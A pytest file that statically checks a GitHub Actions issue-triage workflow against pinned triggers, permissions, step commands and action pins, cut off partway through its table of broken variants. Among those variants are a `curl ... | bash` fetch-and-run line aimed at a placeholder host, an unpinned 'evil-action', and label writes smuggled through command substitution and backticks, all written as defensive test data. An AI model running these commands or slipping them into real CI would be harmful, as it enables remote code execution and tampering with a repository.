"""Static pin: .github/workflows/issue-triage.yml, the daily bug priority label check.

No network, no GitHub: this parses the workflow with PyYAML (the bare key `on` reads
as the boolean True there, as tests/unit/test_change_scope_wiring.py notes) and reads
its text, `.github/workflows/nightly.yml`'s cron, and `.github/workflows/ci.yml`
(parsed, and its `uses:` lines as text for their version comments).
`workflow_problems` returns every problem it finds; the real file must give none, each
broken variant below must give the problem named, and each honest variant none.

What it requires:

- Triggers: exactly `schedule`, `issues`, `label`, and `workflow_dispatch`, so the
  workflow never runs on a pull request or a push and can never report a pull request
  check. `issues` takes exactly the types `labeled`, `unlabeled`, and `reopened` (not
  `opened`: see the workflow's header), and `label` exactly `edited` and `deleted`.
  `schedule` is one daily cron entry (`M H * * *`, both plain numbers) whose minute is
  not a multiple of 5 and whose time is at least 60 minutes, around the clock, from
  every cron time in nightly.yml.
- Concurrency: the top-level `concurrency` is exactly two keys, the group
  `issue-triage-${{ github.event_name }}-${{ github.event.issue.number || 'all' }}`
  and `cancel-in-progress: true`, so an `issues` run is cancelled only by a newer
  `issues` run for the same issue, and an issue or label event never cancels a
  scheduled or hand-started run. No job sets a `concurrency` of its own (a job-level
  group could cancel across issues again, or, through a YAML alias of the top-level
  mapping, read the issue's number a second time). The parsed scan sets the group
  aside by replacing the top-level mapping, not by changing it in place, so an alias
  of that mapping anywhere else is scanned with its group.
- The wait: exactly one `sleep` step, of at least 60 seconds, whose `if:` is exactly
  `github.event_name == 'issues' || github.event_name == 'label'`, before the listing
  in the one job, and short enough that at least 120 seconds of the job's
  `timeout-minutes` are left after it (refused when seconds + 120 > 60 * minutes), and
  no step sets a `timeout-minutes` of its own, so an event-started run reaches the
  listing; with the concurrency above it is what lets a burst of label changes on one
  issue be judged once.
- Permissions: the top-level `permissions` is `{}`, and every job's is exactly
  `contents: read` and `issues: read`.
- Nothing can turn the check off or green on failure: no `continue-on-error`,
  `shell`, or `defaults` key on the workflow, a job, or a step; no `if:` on a job, on
  the listing step, or on the check step; no workflow-level `env`; the job's `env` is
  exactly `ISSUE_LIMIT`, a whole number of at least 500; the listing step's `env` is
  exactly `GH_TOKEN: ${{ github.token }}` and no other step has an `env`.
- Untrusted event text never reaches the job. The one exception is the issue's
  number, in the concurrency group only: with the top-level concurrency group set
  aside once it equals the pinned value, `github.event` followed by anything but
  `_name`, and `github[`, in any letter case, are refused in every parsed key and
  value; every `${{ }}` expression in a parsed key or value is exactly
  `github.event_name` or `github.token`; no step's `run` holds `${{` at all. In the
  text, comments included, a line that matches the same `github.event` pattern is
  refused unless it holds no `#` and, read alone as YAML, is exactly the mapping
  `group: <the pinned group>`, and at most one line may be that. `secrets.` and
  `secrets[` appear nowhere, in any letter case.
- The steps: each `uses` step is `actions/checkout` with `with` exactly
  `persist-credentials: false`; each `run` step holds exactly ONE simple command (no
  `;`, `&&`, `||`, `|`, `&`, and no second line once backslash continuations are
  joined) and no `$(`, backtick, `<(`, or `>(`; that command is `sleep <seconds>`, the
  listing, or the check, and nothing else. Exactly one listing,
  `gh issue list` with `--repo "$GITHUB_REPOSITORY"`, `--state open`,
  `--json number,title,labels`, and `--limit "$ISSUE_LIMIT"` (each given once, as
  `--opt value` or `--opt=value`) and its output redirected to a file; then exactly one
  check, `python3 -I scripts/check_bug_priority_labels.py` with
  `--limit "$ISSUE_LIMIT"` and that same file as its last word; the script exists.
  A shell line `shlex` cannot split is a problem, not a crash.
- Exactly one job, with `runs-on: ubuntu-latest` and an integer `timeout-minutes`
  (so the wait, the listing, and the check run in order in one job).
- Pins: every `uses`, at step level and at job level (a reusable workflow), read from
  the parsed YAML, is `<action>@<40-character commit SHA>` that ci.yml also uses for
  that action; the `uses:` lines read as text carry the same `# v...` comment as
  ci.yml's, and their count equals the parsed count (so a flow-style step such as
  `- {uses: x@main}`, which the line pattern cannot read, is refused).

Limits:

- Text and YAML only: GitHub's evaluation is not modelled. Whether the cron is daily
  is judged by its last three fields being `*`. A shell word is matched exactly after
  `shlex` splitting (POSIX rules, `#` comments), not as bash would expand it: a
  variable that holds a command or an option is not resolved, so a value set outside
  the step (the runner's environment, an action's output) is not seen.
- The expression allowlist reads `${{ }}` in parsed strings; a bare `if:` condition is
  read only by the `github.event` and `secrets` scans, by the rule that the listing
  and check steps carry none, and by the wait's pinned condition. So a bare `if:`
  that reads the whole `github` context without naming `event`, such as
  `if: contains(toJSON(github), 'x')` on the checkout step, passes; an `if:` reaches
  no shell.
- "Exactly one job" counts job keys: a `strategy` matrix on that job, which runs it
  several times side by side, is not refused (each copy waits, lists, and judges).
- What `actions/checkout` and gh do is trusted, and a later change to ci.yml's pin is
  what this file must follow.
- The repository's ruleset is not read: that no required check names this job is a
  setting outside the tree (the triggers make it never report on a pull request).
- The group is compared as a string, spacing included: how GitHub evaluates it (the
  issue's number on an `issues` event, an empty string and so `all` on the other
  three) is GitHub's documented behavior, not tested here. The group must sit on one
  line of the text (a folded or continued scalar is refused), and a mapping that
  repeats a key is read as PyYAML reads it, the last value winning.
- The script's behavior is tests/unit/test_check_bug_priority_labels.py's.
"""

from __future__ import annotations

import copy
import re
import shlex
from pathlib import Path

import pytest
import yaml

REPO_ROOT = Path(__file__).resolve().parents[2]
WORKFLOWS = REPO_ROOT / ".github" / "workflows"
TRIAGE = WORKFLOWS / "issue-triage.yml"
NIGHTLY = WORKFLOWS / "nightly.yml"
CI = WORKFLOWS / "ci.yml"
SCRIPT = "scripts/check_bug_priority_labels.py"

TRIGGERS = {"schedule", "issues", "label", "workflow_dispatch"}
ISSUE_TYPES = {"labeled", "unlabeled", "reopened"}
LABEL_TYPES = {"edited", "deleted"}
CONCURRENCY_GROUP = (
    "issue-triage-${{ github.event_name }}-${{ github.event.issue.number || 'all' }}"
)
CONCURRENCY = {"group": CONCURRENCY_GROUP, "cancel-in-progress": True}
WAIT_IF = "github.event_name == 'issues' || github.event_name == 'label'"
MIN_WAIT_SECONDS = 60
# What an event-started run must have left of its job's timeout after the wait, for
# the checkout, the listing, and the check (each a few seconds on a hosted runner).
WAIT_HEADROOM_SECONDS = 120
JOB_PERMISSIONS = {"contents": "read", "issues": "read"}
LISTING_ENV = {"GH_TOKEN": "${{ github.token }}"}
CHECKOUT_WITH = {"persist-credentials": False}
ALLOWED_EXPRESSIONS = {"github.event_name", "github.token"}
FORBIDDEN_KEYS = ("continue-on-error", "shell", "defaults")
SUBSTITUTIONS = ("$(", "`", "<(", ">(")
LIMIT_VARIABLE = "$ISSUE_LIMIT"
MIN_LIMIT = 500
MIN_GAP_MINUTES = 60
LISTING_OPTIONS = (
    ("--repo", "$GITHUB_REPOSITORY"),
    ("--state", "open"),
    ("--json", "number,title,labels"),
    ("--limit", LIMIT_VARIABLE),
)

_USES = re.compile(r"^\s*(?:-\s+)?uses:\s*(\S+?)@(\S+)(?:\s+#\s*(\S.*))?$")
_SHA = re.compile(r"[0-9a-f]{40}")
_EVENT = re.compile(r"github\s*\.\s*event(?!_name\b)|github\s*\[", re.I)
_SECRET = re.compile(r"secrets\s*[.\[]", re.I)
_EXPRESSION = re.compile(r"\$\{\{(.*?)\}\}", re.S)


def _triggers(workflow: dict):
    return workflow.get("on", workflow.get(True))


def _cron_minutes(cron: str) -> int | None:
    """Minutes past midnight of a daily `M H * * *` cron, or None."""
    fields = str(cron).split()
    if len(fields) != 5 or fields[2:] != ["*", "*", "*"]:
        return None
    minute, hour = fields[0], fields[1]
    if not (minute.isdigit() and hour.isdigit()):
        return None
    if int(minute) > 59 or int(hour) > 23:
        return None
    return int(hour) * 60 + int(minute)


def _crons(workflow: dict) -> list[str]:
    triggers = _triggers(workflow)
    schedule = (triggers.get("schedule") if isinstance(triggers, dict) else None) or []
    return [str(entry.get("cron")) for entry in schedule if isinstance(entry, dict)]


def _strings(node):
    """Every string key and value in a parsed YAML tree."""
    if isinstance(node, str):
        yield node
    elif isinstance(node, dict):
        for key, value in node.items():
            yield from _strings(key)
            yield from _strings(value)
    elif isinstance(node, list):
        for item in node:
            yield from _strings(item)


def _parsed_uses(workflow: dict) -> list[tuple[str, str]]:
    """(label, uses) for every job-level and step-level `uses` of a parsed workflow."""
    found = []
    for job_name, job in (workflow.get("jobs") or {}).items():
        if not isinstance(job, dict):
            continue
        if "uses" in job:
            found.append((f"job {job_name}", str(job["uses"])))
        for index, step in enumerate(job.get("steps") or []):
            if isinstance(step, dict) and "uses" in step:
                found.append((f"job {job_name} step {index}", str(step["uses"])))
    return found


def _uses_comments(text: str) -> list[tuple[str, str, str | None]]:
    """(action, ref, comment) for every `uses:` line of a workflow's text."""
    return [
        (match.group(1), match.group(2), match.group(3))
        for match in map(_USES.match, text.splitlines())
        if match
    ]


def split_commands(run: str) -> list[list[str]]:
    """The words of each simple command in `run`: backslash continuations joined, then
    split at newlines and at `;`, `&&`, `||`, `|`, and `&`, each separator kept as an
    entry of its own (so `a || true` is three entries). Raises ValueError (from shlex)
    on a line it cannot split, such as an unclosed quote."""
    commands = []
    for line in re.sub(r"\\\n", "", run).splitlines():
        lexer = shlex.shlex(line, posix=True, punctuation_chars=";&|")
        lexer.whitespace_split = True
        lexer.commenters = "#"
        words: list[str] = []
        for token in lexer:
            if token and set(token) <= set(";&|"):
                if words:
                    commands.append(words)
                commands.append([token])
                words = []
            else:
                words.append(token)
        if words:
            commands.append(words)
    return commands


def option_values(words: list[str], name: str) -> list[str]:
    """Every value given for `name`, as `name value` or `name=value`."""
    values = []
    for index, word in enumerate(words):
        if word == name and index + 1 < len(words):
            values.append(words[index + 1])
        elif word.startswith(name + "="):
            values.append(word[len(name) + 1 :])
    return values


def _redirect_targets(words: list[str]) -> list[str]:
    targets = []
    for index, word in enumerate(words):
        if word == ">" and index + 1 < len(words):
            targets.append(words[index + 1])
        elif word.startswith(">") and len(word) > 1 and not word.startswith(">>"):
            targets.append(word[1:])
    return targets


def _is_group_line(line: str) -> bool:
    """Whether a line of the text, read alone as YAML, is exactly the pinned group and
    holds no `#` (so no comment can ride on it)."""
    if "#" in line:
        return False
    try:
        return yaml.safe_load(line.strip()) == {"group": CONCURRENCY_GROUP}
    except yaml.YAMLError:
        return False


def _forbidden_keys(where: str, mapping) -> list[str]:
    if not isinstance(mapping, dict):
        return []
    return [f"{where} sets `{key}`" for key in FORBIDDEN_KEYS if key in mapping]


def workflow_problems(workflow: dict, text: str, nightly: dict, ci_text: str) -> list[str]:
    problems: list[str] = []

    # Triggers and schedule.
    triggers = _triggers(workflow)
    if not isinstance(triggers, dict) or set(triggers) != TRIGGERS:
        problems.append(
            f"triggers are {sorted(triggers) if isinstance(triggers, dict) else triggers!r}, "
            f"expected exactly {sorted(TRIGGERS)}"
        )
        triggers = triggers if isinstance(triggers, dict) else {}
    for event, wanted in (("issues", ISSUE_TYPES), ("label", LABEL_TYPES)):
        types = (triggers.get(event) or {}).get("types") if event in triggers else None
        if not isinstance(types, list) or set(types) != wanted or len(types) != len(wanted):
            problems.append(f"{event} types are {types!r}, expected exactly {sorted(wanted)}")

    crons = _crons(workflow)
    nightly_times = [m for m in (_cron_minutes(c) for c in _crons(nightly)) if m is not None]
    if not nightly_times:
        problems.append("nightly.yml has no daily cron to keep away from")
    if len(crons) != 1:
        problems.append(f"schedule has {len(crons)} cron entries, expected 1")
    for cron in crons:
        at = _cron_minutes(cron)
        if at is None:
            problems.append(f"cron {cron!r} is not a daily `M H * * *` with plain numbers")
            continue
        if at % 5 == 0:
            problems.append(f"cron {cron!r} runs on a multiple of 5 minutes")
        for other in nightly_times:
            gap = min(abs(at - other), 24 * 60 - abs(at - other))
            if gap < MIN_GAP_MINUTES:
                problems.append(f"cron {cron!r} runs {gap} minutes from the nightly's")

    concurrency = workflow.get("concurrency")
    concurrency = concurrency if isinstance(concurrency, dict) else {}
    group = concurrency.get("group")
    if group != CONCURRENCY_GROUP:
        problems.append(f"the concurrency group is {group!r}, expected {CONCURRENCY_GROUP!r}")
    if concurrency.get("cancel-in-progress") is not True:
        problems.append(
            f"cancel-in-progress is {concurrency.get('cancel-in-progress')!r}, expected true"
        )
    if set(concurrency) - set(CONCURRENCY):
        problems.append(f"the concurrency keys are {sorted(concurrency)}, expected {CONCURRENCY}")

    # Permissions, and the keys that could turn the check off.
    if workflow.get("permissions") != {}:
        problems.append(f"top-level permissions are {workflow.get('permissions')!r}, expected {{}}")
    problems += _forbidden_keys("the workflow", workflow)
    if "env" in workflow:
        problems.append("the workflow sets a workflow-level env")
    jobs = workflow.get("jobs") or {}
    if not jobs:
        problems.append("the workflow has no job")
    elif len(jobs) != 1:
        problems.append(f"the workflow has {len(jobs)} jobs, expected 1")
    for job_name, job in jobs.items():
        if job.get("permissions") != JOB_PERMISSIONS:
            problems.append(
                f"job {job_name} permissions are {job.get('permissions')!r}, "
                f"expected {JOB_PERMISSIONS}"
            )
        if job.get("runs-on") != "ubuntu-latest":
            problems.append(f"job {job_name} runs on {job.get('runs-on')!r}")
        timeout = job.get("timeout-minutes")
        if isinstance(timeout, bool) or not isinstance(timeout, int):
            problems.append(f"job {job_name} has no integer timeout-minutes")
        problems += _forbidden_keys(f"job {job_name}", job)
        if "if" in job:
            problems.append(f"job {job_name} has an `if:`")
        if "concurrency" in job:
            problems.append(f"job {job_name} sets a job-level `concurrency`")
        env = job.get("env") or {}
        limit = str(env.get(LIMIT_VARIABLE[1:], ""))
        if set(env) != {LIMIT_VARIABLE[1:]} or not limit.isdigit() or int(limit) < MIN_LIMIT:
            problems.append(
                f"job {job_name} env is {env!r}, expected exactly {LIMIT_VARIABLE[1:]} set "
                f"to a whole number of at least {MIN_LIMIT}"
            )

    # Untrusted event text, expressions, and secrets. The pinned group, and only it,
    # may read the issue's number: it is set aside from the parsed scan once it is
    # exactly the pinned value, and its one line is the only line the text scan lets
    # through. The top-level mapping is replaced, not changed in place, so a YAML
    # alias of it anywhere else (the same object to PyYAML) keeps its group and is
    # scanned.
    scanned = copy.deepcopy(workflow)
    if isinstance(scanned.get("concurrency"), dict) and group == CONCURRENCY_GROUP:
        scanned["concurrency"] = {
            key: value for key, value in scanned["concurrency"].items() if key != "group"
        }
    strings = list(_strings(scanned))
    if any(_EVENT.search(item) for item in strings):
        problems.append(
            "the workflow reads a github.event field (only github.event_name may, and "
            "the issue's number only in the concurrency group)"
        )
    group_lines = []
    for number, line in enumerate(text.splitlines(), 1):
        if not _EVENT.search(line):
            continue
        if _is_group_line(line):
            group_lines.append(number)
        else:
            problems.append(
                f"line {number} reads a github.event field outside the concurrency group"
            )
    if len(group_lines) > 1:
        problems.append(f"lines {group_lines} each read a github.event field, expected one")
    for item in strings:
        for expression in _EXPRESSION.findall(item):
            if expression.strip() not in ALLOWED_EXPRESSIONS:
                problems.append(f"expression ${{{{{expression}}}}} is not allowed")
    if any(_SECRET.search(item) for item in [text, *strings]):
        problems.append("the workflow names a secret")

    # The steps.
    listings: list[tuple[str, list[str]]] = []
    checks: list[tuple[str, list[str]]] = []
    waits: list[tuple[str, int, int, object, dict]] = []
    listing_steps_at: list[int] = []
    step_at = -1
    for job_name, job in jobs.items():
        for index, step in enumerate(job.get("steps") or []):
            step_at += 1
            label = f"job {job_name} step {index} ({step.get('name', '')})"
            problems += _forbidden_keys(label, step)
            if "timeout-minutes" in step:
                problems.append(f"{label}: sets a step-level `timeout-minutes`")
            if "uses" in step:
                if not str(step["uses"]).startswith("actions/checkout@"):
                    problems.append(f"{label}: uses {step['uses']!r}, only actions/checkout")
                if step.get("with") != CHECKOUT_WITH:
                    problems.append(f"{label}: with is {step.get('with')!r}, not {CHECKOUT_WITH}")
                if "run" in step:
                    problems.append(f"{label}: has both uses and run")
                continue
            if "run" not in step:
                problems.append(f"{label}: has neither uses nor run")
                continue
            run = str(step["run"])
            if "${{" in run:
                problems.append(f"{label}: run holds a `${{{{ }}}}` expression")
            for token in SUBSTITUTIONS:
                if token in run:
                    problems.append(f"{label}: run holds {token!r}")
            try:
                commands = split_commands(run)
            except ValueError as exc:
                problems.append(f"{label}: run cannot be split ({exc})")
                continue
            for words in commands:
                for at, word in enumerate(words):
                    if word == "gh" and words[at + 1 : at + 3] != ["issue", "list"]:
                        problems.append(f"{label}: runs gh other than `gh issue list`: {words}")
            if len(commands) != 1:
                problems.append(f"{label}: run holds {len(commands)} commands, expected 1")
                continue
            words = commands[0]
            kind = None
            if words[:3] == ["gh", "issue", "list"]:
                kind = "listing"
                listings.append((label, words))
                listing_steps_at.append(step_at)
            elif words[:3] == ["python3", "-I", SCRIPT]:
                kind = "check"
                checks.append((label, words))
            elif len(words) == 2 and words[0] == "sleep" and words[1].isdigit():
                waits.append((label, step_at, int(words[1]), step.get("if"), job))
            else:
                problems.append(f"{label}: runs {words}, not sleep, the listing, or the check")
            if kind is not None and "if" in step:
                problems.append(f"{label}: the {kind} step has an `if:`")
            env = step.get("env")
            if kind == "listing" and env != LISTING_ENV:
                problems.append(f"{label}: env is {env!r}, expected {LISTING_ENV}")
            if kind != "listing" and env is not None:
                problems.append(f"{label}: sets an env")

    if len(waits) != 1:
        problems.append(f"{len(waits)} wait steps run `sleep`, expected 1")
    for label, at, seconds, condition, job in waits:
        if seconds < MIN_WAIT_SECONDS:
            problems.append(f"{label}: the wait is {seconds} seconds, at least {MIN_WAIT_SECONDS}")
        if condition != WAIT_IF:
            problems.append(f"{label}: the wait's `if:` is {condition!r}, expected {WAIT_IF!r}")
        if any(at > listing_at for listing_at in listing_steps_at):
            problems.append(f"{label}: the wait comes after the listing")
        timeout = job.get("timeout-minutes")
        if isinstance(timeout, int) and not isinstance(timeout, bool):
            if seconds + WAIT_HEADROOM_SECONDS > 60 * timeout:
                problems.append(
                    f"{label}: the wait of {seconds} seconds leaves less than "
                    f"{WAIT_HEADROOM_SECONDS} seconds of the job's {timeout} minute timeout"
                )
    if len(listings) != 1:
        problems.append(f"{len(listings)} steps run `gh issue list`, expected 1")
    if len(checks) != 1:
        problems.append(f"{len(checks)} steps run `python3 -I {SCRIPT}`, expected 1")
    if not (REPO_ROOT / SCRIPT).is_file():
        problems.append(f"{SCRIPT} does not exist")
    listing_file = None
    for label, words in listings:
        for option, wanted in LISTING_OPTIONS:
            values = option_values(words, option)
            if values != [wanted]:
                problems.append(f"{label}: {option} is {values!r}, expected [{wanted!r}]")
        targets = _redirect_targets(words)
        if len(targets) != 1:
            problems.append(f"{label}: the listing is not written to one file with `>`")
        else:
            listing_file = targets[0]
    for label, words in checks:
        if option_values(words, "--limit") != [LIMIT_VARIABLE]:
            problems.append(f"{label}: the script's --limit is not {LIMIT_VARIABLE!r}")
        if listing_file is not None and words[-1] != listing_file:
            problems.append(f"{label}: the script reads {words[-1]!r}, not {listing_file!r}")
    if listings and checks:
        all_steps = [step for job in jobs.values() for step in job.get("steps") or []]
        names = [str(step.get("name", "")) for step in all_steps]
        listing_at = next(
            i for i, s in enumerate(all_steps) if "gh issue list" in str(s.get("run"))
        )
        check_at = next(i for i, s in enumerate(all_steps) if SCRIPT in str(s.get("run")))
        if listing_at > check_at:
            problems.append(f"the check runs before the listing: {names}")

    # Pins.
    ci = yaml.safe_load(ci_text)
    ci_refs = {uses for _label, uses in _parsed_uses(ci)}
    ci_comments = {(action, ref): comment for action, ref, comment in _uses_comments(ci_text)}
    parsed = _parsed_uses(workflow)
    for label, uses in parsed:
        action, _, ref = uses.partition("@")
        if not _SHA.fullmatch(ref):
            problems.append(f"{label}: {uses} is not pinned by a commit SHA")
        if uses not in ci_refs:
            problems.append(f"{label}: {uses} is not ci.yml's pin for {action}")
    lines = _uses_comments(text)
    if len(lines) != len(parsed):
        problems.append(
            f"{len(parsed)} uses in the parsed workflow but {len(lines)} `uses:` lines "
            "(a flow-style or otherwise unreadable step)"
        )
    for action, ref, comment in lines:
        if not (comment or "").startswith("v") or ci_comments.get((action, ref)) != comment:
            problems.append(f"{action}@{ref} # {comment} does not carry ci.yml's `# v...` comment")
    return problems


def _real():
    text = TRIAGE.read_text()
    return (
        yaml.safe_load(text),
        text,
        yaml.safe_load(NIGHTLY.read_text()),
        CI.read_text(),
    )


def test_the_issue_triage_workflow_is_wired_as_pinned():
    assert workflow_problems(*_real()) == []


# --- Each broken variant is refused ------------------------------------------------


def _edited(edit):
    """The problems of the real workflow after `edit`, which changes the parsed copy in
    place or returns new text (parsed again, so the text and the tree agree)."""
    workflow, text, nightly, ci_text = _real()
    workflow = copy.deepcopy(workflow)
    result = edit(workflow, text)
    if isinstance(result, str):
        assert result != text, "the edit changed nothing"
        text = result
        workflow = yaml.safe_load(text)
    return workflow_problems(workflow, text, nightly, ci_text)


def _text(old: str, new: str):
    """An edit that replaces `old`, which must occur exactly once, with `new`."""

    def edit(_workflow, text):
        assert text.count(old) == 1, old
        return text.replace(old, new)

    return edit


LISTING_RUN = (
    'run: gh issue list --repo "$GITHUB_REPOSITORY" --state open --limit "$ISSUE_LIMIT" '
    '--json number,title,labels > "$RUNNER_TEMP/open-issues.json"'
)
CHECK_RUN = (
    'run: python3 -I scripts/check_bug_priority_labels.py --limit "$ISSUE_LIMIT" '
    '"$RUNNER_TEMP/open-issues.json"'
)
CHECK_NAME = "      - name: Check the bug priority labels\n"
LISTING_NAME = "      - name: List the open issues\n"
GROUP_LINE = f"  group: {CONCURRENCY_GROUP}\n"


def _job(workflow: dict) -> dict:
    return next(iter(workflow["jobs"].values()))


def _step(workflow: dict, needle: str) -> dict:
    return next(s for s in _job(workflow)["steps"] if needle in str(s.get("run", "")))


def _set_triggers(workflow, value):
    workflow.pop(True, None)
    workflow.pop("on", None)
    workflow[True] = value


BROKEN = {
    "pull_request trigger": (
        lambda w, t: _triggers(w).__setitem__("pull_request", {"branches": ["main"]}),
        "triggers are",
    ),
    "pull_request_target trigger": (
        lambda w, t: _triggers(w).__setitem__("pull_request_target", None),
        "triggers are",
    ),
    "push trigger": (lambda w, t: _triggers(w).__setitem__("push", None), "triggers are"),
    "no schedule": (lambda w, t: _triggers(w).pop("schedule"), "triggers are"),
    "no workflow_dispatch": (lambda w, t: _triggers(w).pop("workflow_dispatch"), "triggers are"),
    "triggers a list": (lambda w, t: _set_triggers(w, ["issues"]), "triggers are"),
    "opened type": (
        lambda w, t: _triggers(w)["issues"]["types"].append("opened"),
        "issues types are",
    ),
    "no unlabeled type": (
        lambda w, t: _triggers(w)["issues"]["types"].remove("unlabeled"),
        "issues types are",
    ),
    "every issue event": (lambda w, t: _triggers(w).__setitem__("issues", None), "issues types"),
    "no label trigger": (lambda w, t: _triggers(w).pop("label"), "triggers are"),
    "label created type": (
        lambda w, t: _triggers(w)["label"]["types"].append("created"),
        "label types are",
    ),
    "cron on the hour": (
        lambda w, t: _triggers(w)["schedule"][0].__setitem__("cron", "0 15 * * *"),
        "multiple of 5",
    ),
    "cron near the nightly": (
        lambda w, t: _triggers(w)["schedule"][0].__setitem__("cron", "37 7 * * *"),
        "minutes from the nightly's",
    ),
    "cron weekly": (
        lambda w, t: _triggers(w)["schedule"][0].__setitem__("cron", "37 15 * * 1"),
        "not a daily",
    ),
    "two crons": (
        lambda w, t: _triggers(w)["schedule"].append({"cron": "41 3 * * *"}),
        "2 cron entries",
    ),
    "top-level read-all": (
        lambda w, t: w.__setitem__("permissions", "read-all"),
        "top-level permissions",
    ),
    "top-level contents read": (
        lambda w, t: w.__setitem__("permissions", {"contents": "read"}),
        "top-level permissions",
    ),
    "issues write": (
        lambda w, t: _job(w)["permissions"].__setitem__("issues", "write"),
        "permissions are",
    ),
    "extra job scope": (
        lambda w, t: _job(w)["permissions"].__setitem__("pull-requests", "read"),
        "permissions are",
    ),
    "no job permissions": (lambda w, t: _job(w).pop("permissions"), "permissions are"),
    "a secret": (
        lambda w, t: t.replace("${{ github.token }}", "${{ secrets.HERD_PAT }}"),
        "names a secret",
    ),
    "a secret by index": (
        _text("${{ github.token }}", "${{ secrets['HERD_PAT'] }}"),
        "names a secret",
    ),
    "event title through env": (
        _text(
            "          GH_TOKEN: ${{ github.token }}\n",
            "          GH_TOKEN: ${{ github.token }}\n"
            "          TITLE: ${{ github.event.issue.title }}\n",
        ),
        "github.event field",
    ),
    "event through github index": (
        _text("${{ github.token }}", "${{ github['event']['issue']['title'] }}"),
        "github.event field",
    ),
    "script or true": (_text(CHECK_RUN, CHECK_RUN + " || true"), "commands, expected 1"),
    "listing or true": (_text(LISTING_RUN, LISTING_RUN + " || true"), "commands, expected 1"),
    "listing or an empty list": (
        _text(LISTING_RUN, LISTING_RUN + " || echo '[]' > \"$RUNNER_TEMP/open-issues.json\""),
        "commands, expected 1",
    ),
    "listing then a second command": (_text(LISTING_RUN, LISTING_RUN + "; true"), "expected 1"),
    "check in the background": (_text(CHECK_RUN, CHECK_RUN + " &"), "commands, expected 1"),
    "check on two lines": (
        _text(CHECK_RUN, CHECK_RUN.replace("run: ", "run: |\n          true\n          ")),
        "commands, expected 1",
    ),
    "gh write through command substitution": (
        _text(
            CHECK_RUN, CHECK_RUN.replace("run: ", "run: echo $(gh issue edit 1 --add-label P0) ")
        ),
        "run holds '$('",
    ),
    "gh write through backticks": (
        _text(CHECK_RUN, CHECK_RUN + " `gh issue edit 1 --add-label P0`"),
        "run holds '`'",
    ),
    "continue-on-error on the check step": (
        _text(CHECK_NAME, CHECK_NAME + "        continue-on-error: true\n"),
        "sets `continue-on-error`",
    ),
    "continue-on-error on the job": (
        _text("    timeout-minutes: 5\n", "    timeout-minutes: 5\n    continue-on-error: true\n"),
        "sets `continue-on-error`",
    ),
    "shell override on the check step": (
        _text(CHECK_NAME, CHECK_NAME + "        shell: sh -c 'exit 0' {0}\n"),
        "sets `shell`",
    ),
    "defaults on the workflow": (
        _text("permissions: {}\n", "permissions: {}\n\ndefaults:\n  run:\n    shell: sh\n"),
        "sets `defaults`",
    ),
    "if on the check step": (
        _text(CHECK_NAME, CHECK_NAME + "        if: github.event_name == 'schedule'\n"),
        "check step has an `if:`",
    ),
    "if on the listing step": (
        _text(LISTING_NAME, LISTING_NAME + "        if: false\n"),
        "listing step has an `if:`",
    ),
    "if on the job": (
        _text("    timeout-minutes: 5\n", "    timeout-minutes: 5\n    if: false\n"),
        "has an `if:`",
    ),
    "limit overridden on the listing step": (
        _text(
            "          GH_TOKEN: ${{ github.token }}\n",
            "          GH_TOKEN: ${{ github.token }}\n          ISSUE_LIMIT: 10\n",
        ),
        "env is",
    ),
    "env on the check step": (
        _text(CHECK_NAME, CHECK_NAME + "        env:\n          GITHUB_REPOSITORY: a/b\n"),
        "sets an env",
    ),
    "workflow-level env": (
        _text("permissions: {}\n", "permissions: {}\n\nenv:\n  ISSUE_LIMIT: 10\n"),
        "workflow-level env",
    ),
    "another repository": (
        _text('--repo "$GITHUB_REPOSITORY"', "--repo someone/else"),
        "--repo is",
    ),
    "state given twice": (_text("--state open", "--state open --state all"), "--state is"),
    "a step that rewrites the script": (
        _text(CHECK_NAME, "      - run: cp /dev/null " + SCRIPT + "\n\n" + CHECK_NAME),
        "not sleep, the listing, or the check",
    ),
    "curl into bash in the wait step": (
        _text("run: sleep 60", "run: curl -s https://example.invalid/x | bash"),
        "commands, expected 1",
    ),
    "check before the listing": (
        lambda w, t: _job(w)["steps"].reverse(),
        "the check runs before the listing",
    ),
    "unsplittable shell line": (
        _text(CHECK_RUN, CHECK_RUN + " 'unclosed"),
        "cannot be split",
    ),
    "concurrency by ref": (
        _text("issue-triage-${{ github.event_name }}", "issue-triage-${{ github.ref }}"),
        "concurrency group is",
    ),
    "flow-style unpinned action": (
        _text(
            "      - name: Let a burst",
            "      - {uses: someone/evil-action@main}\n      - name: Let a burst",
        ),
        "unreadable step",
    ),
    "checkout with another ref": (
        _text(
            "          persist-credentials: false\n",
            "          persist-credentials: false\n          ref: v0.1.0\n",
        ),
        "with is",
    ),
    "a reusable workflow job": (
        lambda w, t: w["jobs"].__setitem__(
            "other", {"uses": "someone/repo/.github/workflows/x.yml@main"}
        ),
        "not pinned by a commit SHA",
    ),
    "event title in run": (
        lambda w, t: _step(w, "gh issue list").__setitem__(
            "run", _step(w, "gh issue list")["run"] + ' # "${{ github.event.issue.title }}"'
        ),
        "github.event",
    ),
    "expression in run": (
        lambda w, t: _step(w, "gh issue list").__setitem__(
            "run",
            _step(w, "gh issue list")["run"].replace(
                "$GITHUB_REPOSITORY", "${{ github.repository }}"
            ),
        ),
        "expression",
    ),
    "gh writes a label": (
        lambda w, t: _step(w, SCRIPT).__setitem__(
            "run", _step(w, SCRIPT)["run"] + " || gh issue edit 1 --add-label bug"
        ),
        "runs gh other than",
    ),
    "no state filter": (
        lambda w, t: _step(w, "gh issue list").__setitem__(
            "run", _step(w, "gh issue list")["run"].replace("--state open", "--state all")
        ),
        "--state is",
    ),
    "fixed limit": (
        lambda w, t: _step(w, "gh issue list").__setitem__(
            "run", _step(w, "gh issue list")["run"].replace('"$ISSUE_LIMIT"', "100")
        ),
        "--limit is",
    ),
    "script without limit": (
        lambda w, t: _step(w, SCRIPT).__setitem__(
            "run", _step(w, SCRIPT)["run"].replace('--limit "$ISSUE_LIMIT" ', "")
        ),
        "the script's --limit",
    ),
    "script reads another file": (
        lambda w, t: _step(w, SCRIPT).__setitem__(
            "run", _step(w, SCRIPT)["run"].replace("open-issues.json", "other.json")
        ),
        "the script reads",
    ),
    "script path renamed": (
        lambda w, t: _step(w, SCRIPT).__setitem__(
            "run", _step(w, SCRIPT)["run"].replace(SCRIPT, "scripts/check_labels.py")
        ),
        f"0 steps run `python3 -I {SCRIPT}`",
    ),
    "script without -I": (
        lambda w, t: _step(w, SCRIPT).__setitem__(
            "run", _step(w, SCRIPT)["run"].replace("python3 -I ", "python3 ")
        ),
        f"0 steps run `python3 -I {SCRIPT}`",
    ),
    "small limit": (lambda w, t: _job(w)["env"].__setitem__("ISSUE_LIMIT", "100"), "ISSUE_LIMIT"),
